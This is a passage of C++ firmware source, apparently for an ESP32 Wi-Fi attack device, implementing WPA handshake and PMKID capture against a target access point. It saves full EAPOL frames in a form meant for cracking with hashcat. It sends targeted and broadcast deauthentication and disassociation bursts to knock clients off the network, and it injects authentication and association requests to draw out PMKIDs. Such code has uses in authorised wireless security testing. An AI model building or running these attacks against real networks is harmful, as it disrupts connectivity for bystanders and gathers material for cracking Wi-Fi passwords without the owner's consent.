        memcmp(handshake_.msg3Client, clientMac, 6) == 0 &&
        handshake_.msg3Replay == replay;
    if (!liveSlotFree && !sameClient) {
        updateCaptureState();
        EventData eapolEvt(EventType::EAPOL_CAPTURED);
        memcpy(eapolEvt.payload.handshake.bssid, config_.targetBssid, 6);
        eapolEvt.payload.handshake.channel = config_.channel;
        eapolEvt.payload.handshake.type = 0;
        EventBus::getInstance().queue(eapolEvt);
        return;
    }

    // If we don't have MSG1 yet, get ANonce from MSG3
    if (!handshake_.hasMsg1) {
        memcpy(handshake_.anonce, keyFrame + 13, 32);
    }

    // Save FULL 802.11 frame for WPA-SEC/hashcat compatibility
    uint16_t copyLen = (frameLen < sizeof(handshake_.msg3Data)) ? frameLen : sizeof(handshake_.msg3Data);
    memcpy(handshake_.msg3Data, frameData, copyLen);
    handshake_.msg3Len = copyLen;
    handshake_.hasMsg3 = true;

    // Record station + replay counter so M3 can pair with M2 when M1 was missed (ADR-0145).
    memcpy(handshake_.msg3Client, clientMac, 6);
    handshake_.msg3Replay = replay;

    // Rolling-status emit (ADR-0164 #9): "EAPOL M3 seen", prio 3.
    emitStatus("EAPOL M3 seen", ui::STATUS_PRIO_MED);

    // Update state (order-independent)
    updateCaptureState();

    // Publish EAPOL captured event for notification
    EventData eapolEvt(EventType::EAPOL_CAPTURED);
    memcpy(eapolEvt.payload.handshake.bssid, config_.targetBssid, 6);
    eapolEvt.payload.handshake.channel = config_.channel;
    eapolEvt.payload.handshake.type = 0; // 4WAY
    EventBus::getInstance().queue(eapolEvt);
}

void HandshakeCapture::processMessage4(const uint8_t* eapolData, uint16_t eapolLen,
                                        const uint8_t* frameData, uint16_t frameLen) {
    (void)eapolData;  // Not needed for MSG4, but kept for consistency
    if (eapolLen < 99) return;
    
    // Save FULL 802.11 frame for WPA-SEC/hashcat compatibility
    uint16_t copyLen = (frameLen < sizeof(handshake_.msg4Data)) ? frameLen : sizeof(handshake_.msg4Data);
    memcpy(handshake_.msg4Data, frameData, copyLen);
    handshake_.msg4Len = copyLen;
    handshake_.hasMsg4 = true;

    // Rolling-status emit (ADR-0164 #10): "EAPOL M4 seen", prio 3.
    emitStatus("EAPOL M4 seen", ui::STATUS_PRIO_MED);

    // Update state (order-independent)
    updateCaptureState();
    
    // Publish EAPOL captured event for notification
    EventData eapolEvt(EventType::EAPOL_CAPTURED);
    memcpy(eapolEvt.payload.handshake.bssid, config_.targetBssid, 6);
    eapolEvt.payload.handshake.channel = config_.channel;
    eapolEvt.payload.handshake.type = 0; // 4WAY
    EventBus::getInstance().queue(eapolEvt);
}

void HandshakeCapture::updateCaptureState() {
    // Check what we have and update state accordingly
    // This is order-independent - we just care about having the right pieces
    
#ifdef ESP32
    LOG_D("HS", "Have: M1=%d M2=%d M3=%d M4=%d",
          handshake_.hasMsg1, handshake_.hasMsg2,
          handshake_.hasMsg3, handshake_.hasMsg4);
#endif

    // Check for complete handshake first (all 4 messages)
    // This is the full 4-way handshake - ideal capture
    if (handshake_.isValid()) {
#ifdef ESP32
        stats_.handshakeTime = millis();
        LOG_I("HS", "COMPLETE! Full 4-way handshake captured (all 4 messages)!");
#endif
        // Rolling-status emit (ADR-0164 #11): "Handshake captured", prio 4.
        emitStatus("Handshake captured", ui::STATUS_PRIO_HIGH);
        waitingForComplete_ = false;  // Cancel grace period
        setState(HandshakeState::COMPLETE);
        
        // Publish EventBus event
        EventData event(EventType::HANDSHAKE_CAPTURED);
        strncpy(event.payload.handshake.ssid, handshake_.ssid, 32);
        memcpy(event.payload.handshake.bssid, handshake_.apBssid, 6);
        event.payload.handshake.channel = handshake_.channel;
        event.payload.handshake.type = 0;  // 4WAY
        EventBus::getInstance().queue(event);
        
        return;
    }
    
    // Check for minimum valid handshake (M2 with MIC/SNonce + ANonce from M1 or M3)
    // Start grace period to wait for remaining messages (M3/M4)
    if (handshake_.isMinimumValid() && !waitingForComplete_) {
#ifdef ESP32
        LOG_I("HS", "Minimum valid reached - starting grace period for remaining messages...");
        graceStartTime_ = millis();
#endif
        waitingForComplete_ = true;
        // Don't trigger callback yet - wait for grace period in update()
    }
    
    // Update intermediate state based on what we have
    if (handshake_.hasMsg3 || handshake_.hasMsg4) {
        if (state_ < HandshakeState::GOT_MSG3) {
            setState(HandshakeState::GOT_MSG3);
        }
    } else if (handshake_.hasMsg2) {
        if (state_ < HandshakeState::GOT_MSG2) {
            setState(HandshakeState::GOT_MSG2);
        }
    } else if (handshake_.hasMsg1) {
        if (state_ < HandshakeState::GOT_MSG1) {
            setState(HandshakeState::GOT_MSG1);
        }
    }
}

#ifdef ESP32
void HandshakeCapture::promiscuousCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (!s_instance_ || !s_instance_->isCapturing()) return;
    
    wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
    uint8_t* payload = pkt->payload;
    uint16_t len = pkt->rx_ctrl.sig_len;
    
    // Frame type/subtype is in first byte
    uint8_t frameControl = payload[0];
    uint8_t frameType = (frameControl & 0x0C) >> 2;
    uint8_t frameSubtype = (frameControl & 0xF0) >> 4;
    
    // Handle management frames (type 0)
    if (type == WIFI_PKT_MGMT && frameType == 0) {
        // Beacon frame only (subtype 8) - NOT Probe Response (subtype 5)
        // WPA-SEC/hcxpcapngtool requires actual Beacon for proper SSID identification
        if (frameSubtype == 8) {
            // BSSID is at offset 16 in management frames
            const uint8_t* bssid = payload + 16;
            
            // Check if from our target BSSID
            if (memcmp(bssid, s_instance_->config_.targetBssid, 6) == 0) {
                // Capture beacon if we don't have one yet
                if (!s_instance_->handshake_.hasBeacon()) {
                    if (s_instance_->handshake_.setBeacon(payload, len)) {
                        LOG_D("HS", "Captured beacon frame (%d bytes)", len);
                    } else {
                        // Fail-loud (slice-0244 item 2): a beacon that exceeds
                        // BEACON_MAX_LEN (modern 11n/ac/ax with heavy IEs) must NOT
                        // silently leave the capture without a beacon — the operator
                        // would see "Saved" and only learn later from WPA-SEC that the
                        // pcap is unusable. Surface it on the serial log and the
                        // rolling-status sink.
                        LOG_W("HS", "Beacon overflow: %u B > %u B max (frame dropped)",
                              (unsigned)len,
                              (unsigned)CapturedHandshake::BEACON_MAX_LEN);
                        s_instance_->emitStatus("Beacon too large (dropped)",
                                                ui::STATUS_PRIO_MED);
                    }
                }
            }
        }
        return;
    }
    
    // Handle data frames (type 2) - check for EAPOL
    if (type == WIFI_PKT_DATA && frameType == 2) {
        s_instance_->processEAPOL(payload, len, pkt->rx_ctrl.rssi);
    }
}
#endif

void HandshakeCapture::sendDeauth() {
#ifdef ESP32
    // Use unified deauth utility for targeted clients + broadcast fallback
    // alsoDisassoc=true sends both deauth and disassoc frames for maximum effectiveness
    const uint32_t beforeSent = stats_.deauthsSent;

    // Send targeted deauth+disassoc to each discovered client
    for (uint8_t i = 0; i < discoveredClientCount_; i++) {
        if (DeauthAttack::sendSingleDeauth(config_.targetBssid, discoveredClients_[i],
                                           DeauthReason::CLASS3_FRAME_FROM_NONASSOC, true)) {
            stats_.deauthsSent += 2;  // Count both deauth and disassoc
            LOG_D("HS", "Sent targeted deauth+disassoc to %02X:%02X:%02X:%02X:%02X:%02X",
                  discoveredClients_[i][0], discoveredClients_[i][1], discoveredClients_[i][2],
                  discoveredClients_[i][3], discoveredClients_[i][4], discoveredClients_[i][5]);
        }
    }

    // Always send broadcast deauth+disassoc as fallback
    if (DeauthAttack::sendSingleDeauth(config_.targetBssid, Deauth80211::BROADCAST_MAC,
                                       DeauthReason::CLASS3_FRAME_FROM_NONASSOC, true)) {
        stats_.deauthsSent += 2;
        if (discoveredClientCount_ == 0) {
            LOG_D("HS", "Sent deauth+disassoc broadcast (%lu/%d)",
                  (unsigned long)(deauthBurstCount_ + 1), config_.deauthCount);
        }
    } else {
        LOG_W("HS", "Deauth TX failed");
    }

    // Rolling-status emit (ADR-0164 #4): "Deauth burst (N frames)", prio 2.
    // Serial parity: covered by the per-client LOG_D and the broadcast LOG_D above.
    const uint32_t sentThisBurst = stats_.deauthsSent - beforeSent;
    if (sentThisBurst > 0) {
        char buf[48];
        std::snprintf(buf, sizeof(buf), "Deauth burst (%u frames)", (unsigned)sentThisBurst);
        emitStatus(buf, ui::STATUS_PRIO_LOW);
    }
#endif
}

void HandshakeCapture::cacheInflightM1(const uint8_t* clientMac, uint64_t replay,
                                        const uint8_t* frameData, uint16_t frameLen,
                                        uint32_t nowMs) {
    // Slice-0244 item 3: cache per-(client, replay) M1 so a second client's M1
    // doesn't evict the first client's state before its M2 lands. Lookup by
    // (mac, replay); on miss, take an invalid slot, else evict the oldest.
    const uint16_t copyLen =
        frameLen < sizeof(inflightM1_[0].data) ? frameLen : sizeof(inflightM1_[0].data);

    int targetIdx = -1;
    int oldestIdx = 0;
    for (int i = 0; i < MAX_INFLIGHT_M1; ++i) {
        const InflightM1Slot& s = inflightM1_[i];
        if (s.valid && s.replay_counter == replay &&
            memcmp(s.client_mac, clientMac, 6) == 0) {
            targetIdx = i;
            break;
        }
        if (!inflightM1_[i].valid) {
            if (targetIdx < 0) targetIdx = i;
        } else if (inflightM1_[i].last_seen_ms < inflightM1_[oldestIdx].last_seen_ms) {
            oldestIdx = i;
        }
    }
    if (targetIdx < 0) targetIdx = oldestIdx;

    InflightM1Slot& slot = inflightM1_[targetIdx];
    // Count an eviction-while-valid when we are about to overwrite a different
    // valid slot (not the same-(mac, replay) refresh path that hit targetIdx
    // via the equality branch, which does not increment).
    if (slot.valid &&
        !(slot.replay_counter == replay &&
          memcmp(slot.client_mac, clientMac, 6) == 0)) {
        ++inflightM1EvictionsWhileValid_;
    }
    memcpy(slot.client_mac, clientMac, 6);
    slot.replay_counter = replay;
    memcpy(slot.data, frameData, copyLen);
    slot.len = copyLen;
    slot.last_seen_ms = nowMs;
    slot.valid = true;
}

bool HandshakeCapture::promoteInflightM1(const uint8_t* clientMac, uint64_t replay) {
    for (int i = 0; i < MAX_INFLIGHT_M1; ++i) {
        InflightM1Slot& s = inflightM1_[i];
        if (!s.valid) continue;
        if (s.replay_counter != replay) continue;
        if (memcmp(s.client_mac, clientMac, 6) != 0) continue;

        // Copy this cached M1 into the live handshake_ slot so hasM1M2Pair()
        // will accept this exchange when the caller's M2 bytes land next.
        const uint16_t copyLen =
            s.len < sizeof(handshake_.msg1Data) ? s.len : sizeof(handshake_.msg1Data);
        memcpy(handshake_.msg1Data, s.data, copyLen);
        handshake_.msg1Len = copyLen;
        handshake_.hasMsg1 = true;
        memcpy(handshake_.msg1Client, s.client_mac, 6);
        handshake_.msg1Replay = s.replay_counter;
        s.valid = false;
        ++inflightM1Promotions_;
        return true;
    }
    ++inflightM1MissAfterM2_;
    return false;
}

void HandshakeCapture::cacheInflightM3(const uint8_t* clientMac, uint64_t replay,
                                        const uint8_t* frameData, uint16_t frameLen,
                                        const uint8_t* anonce, uint32_t nowMs) {
    // Follow-up to slice-0244 item 3: cache per-(client, replay) M3 symmetric
    // to the M1 ring. LRU eviction, same shape as cacheInflightM1.
    const uint16_t copyLen =
        frameLen < sizeof(inflightM3_[0].data) ? frameLen : sizeof(inflightM3_[0].data);

    int targetIdx = -1;
    int oldestIdx = 0;
    for (int i = 0; i < MAX_INFLIGHT_M3; ++i) {
        const InflightM3Slot& s = inflightM3_[i];
        if (s.valid && s.replay_counter == replay &&
            memcmp(s.client_mac, clientMac, 6) == 0) {
            targetIdx = i;
            break;
        }
        if (!inflightM3_[i].valid) {
            if (targetIdx < 0) targetIdx = i;
        } else if (inflightM3_[i].last_seen_ms < inflightM3_[oldestIdx].last_seen_ms) {
            oldestIdx = i;
        }
    }
    if (targetIdx < 0) targetIdx = oldestIdx;

    InflightM3Slot& slot = inflightM3_[targetIdx];
    memcpy(slot.client_mac, clientMac, 6);
    slot.replay_counter = replay;
    memcpy(slot.data, frameData, copyLen);
    slot.len = copyLen;
    memcpy(slot.anonce, anonce, 32);
    slot.last_seen_ms = nowMs;
    slot.valid = true;
}

bool HandshakeCapture::promoteInflightM3(const uint8_t* clientMac, uint64_t m2Replay) {
    // M3's replay counter is M2's + 1 within one exchange (ADR-0145, see
    // hasM2M3Pair). Look up by (client, m2Replay + 1).
    const uint64_t targetReplay = m2Replay + 1;
    for (int i = 0; i < MAX_INFLIGHT_M3; ++i) {
        InflightM3Slot& s = inflightM3_[i];
        if (!s.valid) continue;
        if (s.replay_counter != targetReplay) continue;
        if (memcmp(s.client_mac, clientMac, 6) != 0) continue;

        const uint16_t copyLen =
            s.len < sizeof(handshake_.msg3Data) ? s.len : sizeof(handshake_.msg3Data);
        memcpy(handshake_.msg3Data, s.data, copyLen);
        handshake_.msg3Len = copyLen;
        handshake_.hasMsg3 = true;
        memcpy(handshake_.msg3Client, s.client_mac, 6);
        handshake_.msg3Replay = s.replay_counter;
        // Restore ANonce from M3 when M1 was missed, mirroring the inline path
        // in processMessage3.
        if (!handshake_.hasMsg1) {
            memcpy(handshake_.anonce, s.anonce, 32);
        }
        s.valid = false;
        return true;
    }
    return false;
}

void HandshakeCapture::addDiscoveredClient(const uint8_t* clientMac) {
    // Check if already tracked
    for (uint8_t i = 0; i < discoveredClientCount_; i++) {
        if (memcmp(discoveredClients_[i], clientMac, 6) == 0) {
            return;  // Already known
        }
    }
    
    // Add if space available
    if (discoveredClientCount_ < MAX_DISCOVERED_CLIENTS) {
        memcpy(discoveredClients_[discoveredClientCount_], clientMac, 6);
        discoveredClientCount_++;
#ifdef ESP32
        LOG_D("HS", "Discovered client: %02X:%02X:%02X:%02X:%02X:%02X",
              clientMac[0], clientMac[1], clientMac[2],
              clientMac[3], clientMac[4], clientMac[5]);
#endif
        // Rolling-status emit (ADR-0164 #1): "Client AA:BB:CC:DD:EE:FF", prio 2.
        // Serial parity: covered by the LOG_D above.
        char buf[32];
        std::snprintf(buf, sizeof(buf), "Client %02X:%02X:%02X:%02X:%02X:%02X",
                      clientMac[0], clientMac[1], clientMac[2],
                      clientMac[3], clientMac[4], clientMac[5]);
        emitStatus(buf, ui::STATUS_PRIO_LOW);
    }
}



void HandshakeCapture::checkTimeout() {
    if (config_.timeoutMs == 0) return;  // No timeout
    
#ifdef ESP32
    uint32_t elapsed = millis() - stats_.captureStartTime;
    if (elapsed >= config_.timeoutMs) {
        LOG_I("HS", "Timeout reached");
        setState(HandshakeState::TIMEOUT);
    }
#endif
}

bool HandshakeCapture::extractClientMac(const uint8_t* frame, uint8_t* clientMac) {
    // In 802.11 data frames, address positions depend on To/From DS bits
    // Typically:
    // - To DS=1, From DS=0: Addr1=BSSID, Addr2=SA(client), Addr3=DA
    // - To DS=0, From DS=1: Addr1=DA, Addr2=BSSID, Addr3=SA(client)
    
    uint8_t fcFlags = frame[1];
    bool toDS = (fcFlags & 0x01) != 0;
    bool fromDS = (fcFlags & 0x02) != 0;
    
    if (toDS && !fromDS) {
        // Client to AP: SA is at offset 10
        memcpy(clientMac, frame + 10, 6);
        return true;
    } else if (!toDS && fromDS) {
        // AP to client: DA is at offset 4
        memcpy(clientMac, frame + 4, 6);
        return true;
    }
    
    // Other cases (IBSS, WDS) - just use addr2
    memcpy(clientMac, frame + 10, 6);
    return true;
}

void HandshakeCapture::recordPmkid(const uint8_t* pmkid, const uint8_t* clientMac) {
    pmkid_.reset();
    memcpy(pmkid_.pmkid, pmkid, utils::PMKID_LENGTH);
    memcpy(pmkid_.bssid, config_.targetBssid, 6);
    // The AP computed this PMKID over the station M1 was addressed to, so the
    // hashcat STA MAC must be that client, not our own device MAC.
    memcpy(pmkid_.staMac, clientMac, 6);
    strncpy(pmkid_.ssid, config_.targetSsid, 32);
    pmkid_.ssid[32] = '\0';
    pmkid_.channel = config_.channel;  // locked capture channel, for the manifest record
    hasPMKID_ = true;

#ifdef ESP32
    pmkid_.timestamp = millis();
    LOG_I("HS", "PMKID captured for %s (client %02X:%02X:%02X:%02X:%02X:%02X)",
          pmkid_.ssid, clientMac[0], clientMac[1], clientMac[2],
          clientMac[3], clientMac[4], clientMac[5]);
#endif
    // Rolling-status emit (ADR-0164 #6): "PMKID captured", prio 4.
    // Serial parity: covered by the LOG_I above.
    emitStatus("PMKID captured", ui::STATUS_PRIO_HIGH);

    // Publish PMKID captured event
    EventData pmkidEvt(EventType::PMKID_CAPTURED);
    strncpy(pmkidEvt.payload.handshake.ssid, pmkid_.ssid, 32);
    memcpy(pmkidEvt.payload.handshake.bssid, pmkid_.bssid, 6);
    pmkidEvt.payload.handshake.channel = handshake_.channel;
    pmkidEvt.payload.handshake.type = 1; // PMKID
    EventBus::getInstance().queue(pmkidEvt);
}

#ifdef ESP32
void HandshakeCapture::updateSolicitation(uint32_t now) {
    // Inject-only (ADR-0139): stop once a PMKID lands (recordPmkid already published
    // PMKID_CAPTURED) or once the attempt bound is hit. The caller in update() turns these
    // conditions into the terminal state, so this can run alongside deauth without owning it.
    if (hasPMKID_ || solicitExhausted_) return;
    if (solicitAttempts_ >= SOLICIT_MAX_ATTEMPTS) {
        solicitExhausted_ = true;
        return;
    }

    uint8_t frame[utils::SOLICIT_FRAME_BUF_LEN];
    const uint8_t* src = utils::defaultSolicitStaMac();

    // Second tick of an in-flight pair: the auth went out one or more ticks
    // ago; send the assoc once the measured auth->assoc gap has elapsed.
    if (solicitAuthPending_) {
        if (now - solicitAuthSentMs_ < SOLICIT_INTER_FRAME_MS) return;

        const uint16_t assocLen = utils::buildAssocRequest(frame, sizeof(frame),
                                                           config_.targetBssid, src,
                                                           config_.targetSsid);
        if (assocLen == 0) {
            LOG_E("HS", "Solicit assoc build failed");
            solicitAuthPending_ = false;
            return;
        }
        const TxResult assocTx = RawWiFi::transmit(WiFiInterface::AP, frame, assocLen, false);
        solicitAuthPending_ = false;

        if (!solicitAuthTxOk_ || !assocTx.success) {
            LOG_W("HS", "Solicit TX attempt %u/%u: auth ok=%d assoc ok=%d",
                  (unsigned)solicitAttempts_, (unsigned)SOLICIT_MAX_ATTEMPTS,
                  solicitAuthTxOk_, assocTx.success);
        } else {
            LOG_I("HS", "Solicit PMKID attempt %u/%u sent",
                  (unsigned)solicitAttempts_, (unsigned)SOLICIT_MAX_ATTEMPTS);
            // Rolling-status emit (ADR-0164 #5): "PMKID solicit sent", prio 3.
            // Serial parity: covered by the LOG_I above.
            emitStatus("PMKID solicit sent", ui::STATUS_PRIO_MED);
        }
        return;
    }

    // Ready tick: start a new pair once the inter-attempt interval has elapsed.
    if (now - solicitLastMs_ < SOLICIT_INTERVAL_MS) return;
    solicitLastMs_ = now;
    ++solicitAttempts_;  // count before sending so a wedged send still advances the bound

    const uint16_t authLen =
        utils::buildAuthRequest(frame, sizeof(frame), config_.targetBssid, src);
    if (authLen == 0) { LOG_E("HS", "Solicit auth build failed"); return; }
    const TxResult authTx = RawWiFi::transmit(WiFiInterface::AP, frame, authLen, false);

    // Latch auth outcome + send time; the next tick will send the assoc once
    // SOLICIT_INTER_FRAME_MS has elapsed, matching the measured gap that
    // drew M1 (ADR-0138) without a delay() on the UI task.
    solicitAuthTxOk_ = authTx.success;
    solicitAuthSentMs_ = now;
    solicitAuthPending_ = true;
}
#endif

} // namespace adversary
